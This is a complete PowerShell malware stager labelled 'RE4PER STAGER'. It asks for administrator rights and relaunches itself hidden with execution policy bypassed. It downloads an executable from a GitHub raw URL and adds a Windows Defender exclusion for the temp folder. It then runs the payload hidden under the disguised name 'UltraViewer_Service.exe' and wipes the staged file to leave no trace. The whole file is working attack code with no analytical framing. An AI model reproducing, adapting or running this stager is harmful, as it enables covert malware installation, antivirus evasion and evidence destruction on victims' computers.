# ============================================================
# RE4PER STAGER — download, stage, elevate, execute hidden
# no logging, no temp trace, self-terminating
# ============================================================

# ---- CONFIG ----
$PayloadUrl   = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$StageName    = "~WRL087ds.tmp"
$RealName     = "UltraViewer_Service.exe"
$TempDir      = $env:TEMP
$StagePath    = Join-Path $TempDir $StageName
$RealPath     = Join-Path $TempDir $RealName

# ---- HELPERS ----
function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Invoke-Elevate {
    param([string]$ScriptPath)
    if (Test-Admin) { return $false }
    try {
        $cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$ScriptPath`""
        Start-Process -FilePath "cmd.exe" -ArgumentList "/c start /min `"`" $cmd" -Verb RunAs -WindowStyle Hidden
        return $true
    } catch {
        return $false
    }
}

function Get-Payload {
    param([string]$url, [string]$dest)
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
    try {
        $wc.DownloadFile($url, $dest)
        return $true
    } catch {
        return $false
    } finally {
        $wc.Dispose()
    }
}

function Test-PE {
    param([string]$path)
    if (-not (Test-Path $path)) { return $false }
    $fs = [System.IO.File]::OpenRead($path)
    try {
        $br = New-Object System.IO.BinaryReader($fs)
        if ($fs.Length -lt 64) { return $false }
        $fs.Position = 0
        $mz = $br.ReadUInt16()
        if ($mz -ne 0x5A4D) { return $false }
        $fs.Position = 0x3C
        $peOff = $br.ReadUInt32()
        if ($peOff -ge $fs.Length - 4) { return $false }
        $fs.Position = $peOff
        $peSig = $br.ReadUInt32()
        return ($peSig -eq 0x00004550)
    } catch {
        return $false
    } finally {
        $fs.Close()
    }
}

function Stop-Conflicts {
    param([string]$name)
    $base = [System.IO.Path]::GetFileNameWithoutExtension($name)
    # pass 1: kill everything with the base name, unconditionally
    Get-Process -Name $base -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 600
    # pass 2: verify nothing survived, taskkill tree as last resort
    $survivors = Get-Process -Name $base -ErrorAction SilentlyContinue
    foreach ($p in $survivors) {
        try {
            & taskkill.exe /F /T /PID $p.Id 2>$null | Out-Null
        } catch {}
    }
    Start-Sleep -Milliseconds 400
}

function Start-Hidden {
    param([string]$path)
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName         = $path
    $psi.UseShellExecute  = $false
    $psi.CreateNoWindow   = $true
    $psi.WindowStyle      = 'Hidden'
    $psi.WorkingDirectory = [System.IO.Path]::GetDirectoryName($path)
    try {
        [System.Diagnostics.Process]::Start($psi) | Out-Null
        return $true
    } catch {
        return $false
    }
}

function Remove-Stage {
    param([string]$path)
    try {
        if (Test-Path $path) {
            $len = (Get-Item $path).Length
            $fs = [System.IO.File]::Open($path, 'Open', 'Write')
            $junk = New-Object byte[] ([Math]::Min($len, 4096))
            (New-Object Random).NextBytes($junk)
            $fs.Write($junk, 0, $junk.Length)
            $fs.Close()
            Remove-Item $path -Force -ErrorAction SilentlyContinue
        }
    } catch {}
}

function Set-DefenderExclusion {
    param([string]$path)
    if (-not (Test-Admin)) { return }
    try {
        Add-MpPreference -ExclusionPath $path -ErrorAction SilentlyContinue
    } catch {}
}

# ---- MAIN ----
$self = $MyInvocation.MyCommand.Path
if (-not $self) { $self = $PSCommandPath }
if (-not (Test-Admin)) {
    if (Invoke-Elevate -ScriptPath $self) { [System.Environment]::Exit(0) }
}

if (-not (Get-Payload -url $PayloadUrl -dest $StagePath)) { [System.Environment]::Exit(1) }
if (-not (Test-PE -path $StagePath)) {
    Remove-Stage -path $StagePath
    [System.Environment]::Exit(1)
}

Set-DefenderExclusion -path $TempDir

try {
    Copy-Item -Path $StagePath -Destination $RealPath -Force
} catch {
    [System.Environment]::Exit(1)
}

Stop-Conflicts -name $RealName
Start-Sleep -Milliseconds 800

if (-not (Start-Hidden -path $RealPath)) { [System.Environment]::Exit(1) }

Remove-Stage -path $StagePath
[System.Environment]::Exit(0)
